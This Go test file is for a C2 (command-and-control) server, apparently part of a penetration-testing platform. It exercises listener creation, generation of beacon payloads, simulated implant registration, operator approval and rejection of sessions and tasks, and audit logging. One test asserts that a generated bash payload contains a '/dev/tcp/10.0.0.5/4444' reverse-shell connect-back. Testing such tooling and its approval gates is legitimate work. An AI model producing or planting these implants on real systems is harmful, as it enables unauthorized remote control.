package server

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	c2native "github.com/Autumn-27/artex/c2/native"
	"github.com/Autumn-27/artex/c2/protocol"
	"github.com/Autumn-27/artex/db"
)

// createC2TestTask 走 DB 直接建任务（C2 服务以 int64 任务 id 为硬边界；
// HTTP API 的任务 id 是字符串表示，测试里不需要经过那层）。
func createC2TestTask(t *testing.T, s *Server) int64 {
	t.Helper()
	task, err := s.m.pg.CreateTask("C2 API 测试", "goal", nil, 0, 0)
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	t.Cleanup(func() { _ = s.m.pg.DeleteTask(task.ID) })
	return task.ID
}

func freeListenerPort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	_ = ln.Close()
	return port
}

func containsAll(s string, subs ...string) bool {
	for _, sub := range subs {
		if !bytes.Contains([]byte(s), []byte(sub)) {
			return false
		}
	}
	return true
}

func c2Itoa(n int) string {
	b, _ := json.Marshal(n)
	return string(b)
}

// 原生 C2 管理面：建监听器 → 生成载荷 → 列表/事件可读 → 停止/删除。
func TestNativeC2ListenerAndPayloadHTTP(t *testing.T) {
	m, err := NewManager(tempDir(t), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	defer m.Close()
	td := tempDir(t)
	s := newTestServer(t, context.Background(), m, td, td, td)
	defer s.Shutdown()
	taskID := createC2TestTask(t, s)
	tok, err := signTestJWT(s)
	if err != nil {
		t.Fatal(err)
	}
	do := func(method, path string, body any) (int, map[string]any) {
		var rdr *bytes.Reader
		if body != nil {
			b, _ := json.Marshal(body)
			rdr = bytes.NewReader(b)
		} else {
			rdr = bytes.NewReader(nil)
		}
		req := httptest.NewRequest(method, path, rdr)
		req.Header.Set("Authorization", "Bearer "+tok)
		rec := httptest.NewRecorder()
		s.Handler().ServeHTTP(rec, req)
		var out map[string]any
		_ = json.Unmarshal(rec.Body.Bytes(), &out)
		return rec.Code, out
	}
	port := freeListenerPort(t)
	code, created := do("POST", "/api/c2n/listeners", map[string]any{
		"task_id": taskID, "name": "e2e-c2", "kind": "http", "bind_host": "127.0.0.1",
		"port": port, "base_url": "http://127.0.0.1:" + c2Itoa(port),
	})
	if code != 200 {
		t.Fatalf("create listener: %d %v", code, created)
	}
	l, _ := created["listener"].(map[string]any)
	lid := int64(l["id"].(float64))
	t.Cleanup(func() { _, _ = do("DELETE", "/api/c2n/listeners/"+c2Itoa(int(lid)), nil) })

	code, payloadOut := do("POST", "/api/c2n/listeners/"+c2Itoa(int(lid))+"/payload", map[string]any{
		"os": "linux", "format": "python",
	})
	if code != 200 {
		t.Fatalf("generate payload: %d %v", code, payloadOut)
	}
	script, _ := payloadOut["script"].(string)
	if len(script) < 500 || !containsAll(script, "register", "poll", "result") {
		t.Fatalf("payload script 不完整")
	}
	code, listed := do("GET", "/api/c2n/listeners?task_id="+c2Itoa(int(taskID)), nil)
	if code != 200 {
		t.Fatalf("list listeners: %d", code)
	}
	if rows, _ := listed["listeners"].([]any); len(rows) != 1 {
		t.Fatalf("listeners: %v", listed)
	}
	code, ev := do("GET", "/api/c2n/events?listener_id="+c2Itoa(int(lid)), nil)
	if code != 200 {
		t.Fatalf("events: %d", code)
	}
	if evs, _ := ev["events"].([]any); len(evs) == 0 {
		t.Fatalf("应有启动/载荷事件")
	}
	code, _ = do("POST", "/api/c2n/listeners/"+c2Itoa(int(lid))+"/stop", nil)
	if code != 200 {
		t.Fatalf("stop: %d", code)
	}
}

// 公开版审批边界（HTTP 面，真实 beacon）：注册落 pending → 未批准不能下发
// 任务 → approve 后才能下发 → 拒绝是终态且不能再批准、审批留痕。
func TestC2SessionApprovalFlowHTTP(t *testing.T) {
	m, err := NewManager(tempDir(t), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	defer m.Close()
	td := tempDir(t)
	s := newTestServer(t, context.Background(), m, td, td, td)
	defer s.Shutdown()
	if s.c2native == nil {
		t.Fatal("c2native must be initialized when pg is available")
	}
	taskID := createC2TestTask(t, s)

	tok, _ := signTestJWT(s)
	do := func(method, path string, body any) (int, map[string]any) {
		var rdr *bytes.Reader
		if body != nil {
			b, _ := json.Marshal(body)
			rdr = bytes.NewReader(b)
		} else {
			rdr = bytes.NewReader(nil)
		}
		req := httptest.NewRequest(method, path, rdr)
		req.Header.Set("Authorization", "Bearer "+tok)
		rec := httptest.NewRecorder()
		s.Handler().ServeHTTP(rec, req)
		var out map[string]any
		_ = json.Unmarshal(rec.Body.Bytes(), &out)
		return rec.Code, out
	}

	// 建监听器 + 生成载荷（走 API，拿到真实 path_token 与 vault secret）。
	port := freeListenerPort(t)
	code, created := do("POST", "/api/c2n/listeners", map[string]any{
		"task_id": taskID, "name": "appr-flow", "kind": "http", "bind_host": "127.0.0.1",
		"port": port, "base_url": "http://127.0.0.1:" + c2Itoa(port),
	})
	if code != 200 {
		t.Fatalf("create listener: %d %v", code, created)
	}
	l, _ := created["listener"].(map[string]any)
	lid := int64(l["id"].(float64))
	t.Cleanup(func() { _, _ = do("DELETE", "/api/c2n/listeners/"+c2Itoa(int(lid)), nil) })
	if s.vault == nil {
		t.Skip("vault unavailable")
	}
	code, payloadOut := do("POST", "/api/c2n/listeners/"+c2Itoa(int(lid))+"/payload", map[string]any{"os": "linux"})
	if code != 200 {
		t.Fatalf("payload: %d %v", code, payloadOut)
	}
	row, err := m.PG().GetC2Listener(lid)
	if err != nil || row == nil {
		t.Fatalf("load listener: %v", err)
	}
	var secretRef int64
	if err := m.PG().QueryRow(`SELECT secret_ref FROM c2_payloads WHERE listener_id=$1 AND revoked_at IS NULL ORDER BY id DESC LIMIT 1`, lid).
		Scan(&secretRef); err != nil {
		t.Fatalf("load payload: %v", err)
	}
	secret, err := s.c2SecretResolver(context.Background(), secretRef)
	if err != nil || secret == "" {
		t.Fatalf("resolve secret: %v", err)
	}
	knownToken := c2RandHex(16)
	if err := m.PG().CreateC2Payload(&db.C2Payload{ListenerID: lid,
		TokenHash: c2native.TokenHash(knownToken), SecretRef: secretRef,
		OS: "linux", Format: "python", CreatedBy: "test"}); err != nil {
		t.Fatal(err)
	}

	register := func(host, nonce string) (string, *db.C2Session) {
		reg, _ := json.Marshal(map[string]any{"payload_token": knownToken, "ts": time.Now().Unix(),
			"nonce": nonce, "host": host, "username": "u", "os": "linux", "arch": "amd64", "pid": 11})
		base := fmt.Sprintf("http://127.0.0.1:%d/c2/%s/", port, row.PathToken)
		req, _ := http.NewRequest(http.MethodPost, base+"register", bytes.NewReader(reg))
		req.Header.Set("X-C2-Sign", protocol.Sign([]byte(secret), reg))
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		var regOut struct {
			SessionID string `json:"session_id"`
		}
		_ = json.NewDecoder(resp.Body).Decode(&regOut)
		resp.Body.Close()
		if resp.StatusCode != 200 {
			t.Fatalf("register: %d", resp.StatusCode)
		}
		sessions, err := m.PG().ListC2Sessions(taskID, lid)
		if err != nil {
			t.Fatal(err)
		}
		for i := range sessions {
			if sessions[i].SessionID == regOut.SessionID {
				return regOut.SessionID, &sessions[i]
			}
		}
		t.Fatal("registered session row not found")
		return "", nil
	}

	// 会话 1：批准流。
	_, sess := register("lab-approve", "flow-appr-"+c2RandHex(6))
	if sess.Status != "pending" {
		t.Fatalf("registered session must be pending, got %q", sess.Status)
	}
	// pending 会话不能下发任务。
	code, out := do("POST", "/api/c2n/sessions/"+c2Itoa(int(sess.ID))+"/tasks", map[string]any{"command": "id"})
	if code == 200 {
		t.Fatalf("enqueue to pending session must fail, got %d %v", code, out)
	}
	// 批准 → online。
	code, out = do("POST", "/api/c2n/sessions/"+c2Itoa(int(sess.ID))+"/approve", map[string]any{"approve": true})
	if code != 200 {
		t.Fatalf("approve: %d %v", code, out)
	}
	got, err := m.PG().GetC2Session(sess.ID)
	if err != nil || got == nil || got.Status != "online" {
		t.Fatalf("session after approve: %v %+v", err, got)
	}
	// 在线后可下发（走 manager 校验）。
	if _, err := s.c2native.EnqueueTask(context.Background(), sess.ID, "id", "approved"); err != nil {
		t.Fatalf("enqueue after approve: %v", err)
	}

	// 会话 2：拒绝流（终态 + 不能再批准 + 审批事件留痕）。
	_, sess2 := register("lab-reject", "flow-rej-"+c2RandHex(6))
	code, _ = do("POST", "/api/c2n/sessions/"+c2Itoa(int(sess2.ID))+"/approve", map[string]any{"approve": false})
	if code != 200 {
		t.Fatalf("reject: %d", code)
	}
	got2, _ := m.PG().GetC2Session(sess2.ID)
	if got2 == nil || got2.Status != "rejected" {
		t.Fatalf("rejected session must be terminal, got %+v", got2)
	}
	code, _ = do("POST", "/api/c2n/sessions/"+c2Itoa(int(sess2.ID))+"/approve", map[string]any{"approve": true})
	if code == 200 {
		t.Fatal("approve after reject must fail")
	}
	var n int
	if err := m.PG().QueryRow(`SELECT COUNT(*) FROM c2_events WHERE session_id=$1 AND category='approval'`, sess2.ID).Scan(&n); err != nil {
		t.Fatal(err)
	}
	if n < 1 {
		t.Fatal("reject must write an approval event")
	}
}

// Agent 工具面（C2ApproveTask）与 HTTP 面必须同一套拒绝语义：拒绝即终态，
// 否则 agent 拒绝后任务还留在 pending，beacon 仍可能取到并执行。
func TestC2ApproveTaskRejectTerminates(t *testing.T) {
	m, err := NewManager(tempDir(t), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	defer m.Close()
	td := tempDir(t)
	s := newTestServer(t, context.Background(), m, td, td, td)
	taskID := createC2TestTask(t, s)

	tok := "agent-reject-token-" + c2RandHex(6)
	l := &db.C2Listener{TaskID: taskID, Name: "agent-reject", Kind: "http",
		BindHost: "127.0.0.1", Port: 0, PathToken: tok, Status: "stopped"}
	// 上一次失败运行可能留下同 token 的行（path_token 唯一）。
	_, _ = m.PG().Exec(`DELETE FROM c2_listeners WHERE path_token=$1`, tok)
	if err := m.PG().CreateC2Listener(l); err != nil {
		t.Fatalf("create listener: %v", err)
	}
	t.Cleanup(func() { _, _ = m.PG().Exec(`DELETE FROM c2_listeners WHERE id=$1`, l.ID) })
	sess := &db.C2Session{ListenerID: l.ID, SessionID: "agent-reject-sess-" + c2RandHex(6), Host: "h", Status: "online"}
	if err := m.PG().UpsertC2Session(sess); err != nil {
		t.Fatalf("create session: %v", err)
	}
	row := &db.C2Task{SessionID: sess.ID, Command: "echo x", ApprovalStatus: "required"}
	if err := m.PG().CreateC2Task(row); err != nil {
		t.Fatalf("create task: %v", err)
	}

	if err := s.C2ApproveTask(context.Background(), taskID, row.ID, false); err != nil {
		t.Fatalf("reject via agent: %v", err)
	}
	var status, approval string
	if err := m.PG().QueryRow(`SELECT status, approval_status FROM c2_tasks WHERE id=$1`, row.ID).
		Scan(&status, &approval); err != nil {
		t.Fatal(err)
	}
	if status != "cancelled" || approval != "rejected" {
		t.Fatalf("agent reject = %s/%s, want cancelled/rejected", status, approval)
	}
	if pending, _ := m.PG().TakePendingC2Tasks(sess.ID, 10); len(pending) != 0 {
		t.Fatalf("rejected task still delivered: %+v", pending)
	}
	if err := s.C2ApproveTask(context.Background(), taskID, row.ID, false); err == nil {
		t.Fatal("second reject should fail (not pending)")
	}
	if err := s.C2ApproveTask(context.Background(), taskID, row.ID, true); err == nil {
		t.Fatal("approve after reject should fail (not pending)")
	}
}

// 批准与拒绝都要写 approval 事件（审计对称）。
func TestC2ApproveWritesEvent(t *testing.T) {
	m, err := NewManager(tempDir(t), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	defer m.Close()
	td := tempDir(t)
	s := newTestServer(t, context.Background(), m, td, td, td)
	taskID := createC2TestTask(t, s)
	tok := "agent-approve-token-" + c2RandHex(6)
	l := &db.C2Listener{TaskID: taskID, Name: "agent-approve", Kind: "http",
		BindHost: "127.0.0.1", Port: 0, PathToken: tok, Status: "stopped"}
	_, _ = m.PG().Exec(`DELETE FROM c2_listeners WHERE path_token=$1`, tok)
	if err := m.PG().CreateC2Listener(l); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _, _ = m.PG().Exec(`DELETE FROM c2_listeners WHERE id=$1`, l.ID) })
	sess := &db.C2Session{ListenerID: l.ID, SessionID: "agent-approve-sess-" + c2RandHex(6), Host: "h", Status: "online"}
	if err := m.PG().UpsertC2Session(sess); err != nil {
		t.Fatal(err)
	}
	row := &db.C2Task{SessionID: sess.ID, Command: "id", ApprovalStatus: "required"}
	if err := m.PG().CreateC2Task(row); err != nil {
		t.Fatal(err)
	}
	if err := s.C2ApproveTask(context.Background(), taskID, row.ID, true); err != nil {
		t.Fatal(err)
	}
	var n int
	if err := m.PG().QueryRow(`SELECT COUNT(*) FROM c2_events WHERE session_id=$1 AND category='approval' AND message LIKE '%已批准%'`, sess.ID).Scan(&n); err != nil {
		t.Fatal(err)
	}
	if n != 1 {
		t.Fatalf("approval events=%d want 1", n)
	}
}

// 真实 beacon 链路的会话审批（HTTP 面触发，非直接调 manager）：注册 →
// HTTP approve → poll 收到任务。同时断言 bootstrap secret/token 不进事件。
func TestC2BeaconApprovalViaHTTP(t *testing.T) {
	m, err := NewManager(tempDir(t), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	defer m.Close()
	td := tempDir(t)
	s := newTestServer(t, context.Background(), m, td, td, td)
	defer s.Shutdown()
	taskID := createC2TestTask(t, s)
	if s.vault == nil {
		t.Skip("vault unavailable")
	}

	tok, _ := signTestJWT(s)
	do := func(method, path string, body any) (int, map[string]any) {
		var rdr *bytes.Reader
		if body != nil {
			b, _ := json.Marshal(body)
			rdr = bytes.NewReader(b)
		} else {
			rdr = bytes.NewReader(nil)
		}
		req := httptest.NewRequest(method, path, rdr)
		req.Header.Set("Authorization", "Bearer "+tok)
		rec := httptest.NewRecorder()
		s.Handler().ServeHTTP(rec, req)
		var out map[string]any
		_ = json.Unmarshal(rec.Body.Bytes(), &out)
		return rec.Code, out
	}

	port := freeListenerPort(t)
	code, created := do("POST", "/api/c2n/listeners", map[string]any{
		"task_id": taskID, "name": "beacon-approve", "kind": "http", "bind_host": "127.0.0.1",
		"port": port, "base_url": "http://127.0.0.1:" + c2Itoa(port),
	})
	if code != 200 {
		t.Fatalf("create listener: %d %v", code, created)
	}
	l, _ := created["listener"].(map[string]any)
	lid := int64(l["id"].(float64))
	t.Cleanup(func() { _, _ = do("DELETE", "/api/c2n/listeners/"+c2Itoa(int(lid)), nil) })
	code, payloadOut := do("POST", "/api/c2n/listeners/"+c2Itoa(int(lid))+"/payload", map[string]any{"os": "linux"})
	if code != 200 {
		t.Fatalf("payload: %d %v", code, payloadOut)
	}
	row, err := m.PG().GetC2Listener(lid)
	if err != nil || row == nil {
		t.Fatalf("load listener: %v", err)
	}

	// 模拟植入体注册（读库里的 payload token + vault secret）。
	var tokenHashStr string
	var secretRef int64
	if err := m.PG().QueryRow(`SELECT token_hash, secret_ref FROM c2_payloads WHERE listener_id=$1 AND revoked_at IS NULL ORDER BY id DESC LIMIT 1`, lid).
		Scan(&tokenHashStr, &secretRef); err != nil {
		t.Fatalf("load payload: %v", err)
	}
	secret, err := s.c2SecretResolver(context.Background(), secretRef)
	if err != nil || secret == "" {
		t.Fatalf("resolve secret: %v", err)
	}
	// 反推原始 token：直接生成一个已知 token 的载荷行替代（token hash 单向）。
	// 简化：再生成一个载荷但自己持有 token —— 改走 vault 前先生成 token 行。
	plaintextToken := c2RandHex(16)
	if err := m.PG().CreateC2Payload(&db.C2Payload{ListenerID: lid,
		TokenHash: c2native.TokenHash(plaintextToken), SecretRef: secretRef,
		OS: "linux", Format: "python", CreatedBy: "test"}); err != nil {
		t.Fatal(err)
	}

	reg, _ := json.Marshal(map[string]any{"payload_token": plaintextToken, "ts": time.Now().Unix(),
		"nonce": "http-appr-" + c2RandHex(6), "host": "lab-http", "username": "u", "os": "linux", "arch": "amd64", "pid": 9})
	base := fmt.Sprintf("http://127.0.0.1:%d/c2/%s/", port, row.PathToken)
	req, _ := http.NewRequest(http.MethodPost, base+"register", bytes.NewReader(reg))
	req.Header.Set("X-C2-Sign", protocol.Sign([]byte(secret), reg))
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	var regOut struct {
		SessionID string `json:"session_id"`
	}
	_ = json.NewDecoder(resp.Body).Decode(&regOut)
	resp.Body.Close()
	if resp.StatusCode != 200 {
		t.Fatalf("register: %d", resp.StatusCode)
	}

	sessions, err := m.PG().ListC2Sessions(taskID, lid)
	if err != nil || len(sessions) == 0 {
		t.Fatalf("sessions: %v %+v", err, sessions)
	}
	sessRow := sessions[0]
	if sessRow.Status != "pending" {
		t.Fatalf("session must be pending, got %q", sessRow.Status)
	}

	// HTTP 面批准。
	code, out := do("POST", "/api/c2n/sessions/"+c2Itoa(int(sessRow.ID))+"/approve", map[string]any{"approve": true})
	if code != 200 {
		t.Fatalf("approve: %d %v", code, out)
	}
	// 下发任务并从 beacon 侧 poll。
	if _, err := s.c2native.EnqueueTask(context.Background(), sessRow.ID, "id", "approved"); err != nil {
		t.Fatal(err)
	}
	key, _ := protocol.DeriveSessionKey([]byte(secret), row.PathToken, regOut.SessionID)
	env, _ := json.Marshal(map[string]any{"ts": time.Now().Unix(), "seq": 1})
	sealed, _ := protocol.Seal(key, env)
	body, _ := json.Marshal(map[string]any{"data": sealed})
	resp, err = http.Post(base+"poll?sid="+regOut.SessionID, "application/json", bytes.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	var pollOut struct {
		Data string `json:"data"`
	}
	_ = json.NewDecoder(resp.Body).Decode(&pollOut)
	resp.Body.Close()
	pt, err := protocol.Open(key, pollOut.Data)
	if err != nil {
		t.Fatal(err)
	}
	var polled struct {
		Tasks []json.RawMessage `json:"tasks"`
	}
	_ = json.Unmarshal(pt, &polled)
	if len(polled.Tasks) != 1 {
		t.Fatalf("post-approval poll must deliver the task: %s", pt)
	}

	// bootstrap secret / payload token 不落事件。
	events, _ := m.PG().ListC2Events(lid, 100)
	for _, e := range events {
		if containsAll(e.Message, secret, plaintextToken) {
			t.Fatalf("secret/token leaked into event: %q", e.Message)
		}
	}
}

func TestC2BashPayloadRendering(t *testing.T) {
	httpScript, err := renderBashC2Script(
		&db.C2Listener{Kind: "https", BindHost: "0.0.0.0", Port: 8443},
		c2native.PayloadParams{
			BaseURL:      "https://c2.example.com:8443",
			PathToken:    "abc",
			PayloadToken: "tok-123",
			Secret:       "c2VjcmV0",
			PollSeconds:  15,
			JitterPct:    20,
			InsecureTLS:  true,
		},
		ConnectBack{LHOST: "c2.example.com", LPORT: 8443},
	)
	if err != nil {
		t.Fatalf("renderBashC2Script https failed: %v", err)
	}
	if !strings.Contains(httpScript, "#!/usr/bin/env bash") || !strings.Contains(httpScript, "base64.b64decode") {
		t.Fatalf("unexpected https bash c2 payload:\n%s", httpScript)
	}

	tcpScript, err := renderBashC2Script(
		&db.C2Listener{Kind: "tcp", BindHost: "0.0.0.0", Port: 4444},
		c2native.PayloadParams{},
		ConnectBack{LHOST: "10.0.0.5", LPORT: 4444},
	)
	if err != nil {
		t.Fatalf("renderBashC2Script tcp failed: %v", err)
	}
	if !strings.Contains(tcpScript, "/dev/tcp/10.0.0.5/4444") {
		t.Fatalf("unexpected tcp bash c2 payload:\n%s", tcpScript)
	}
}
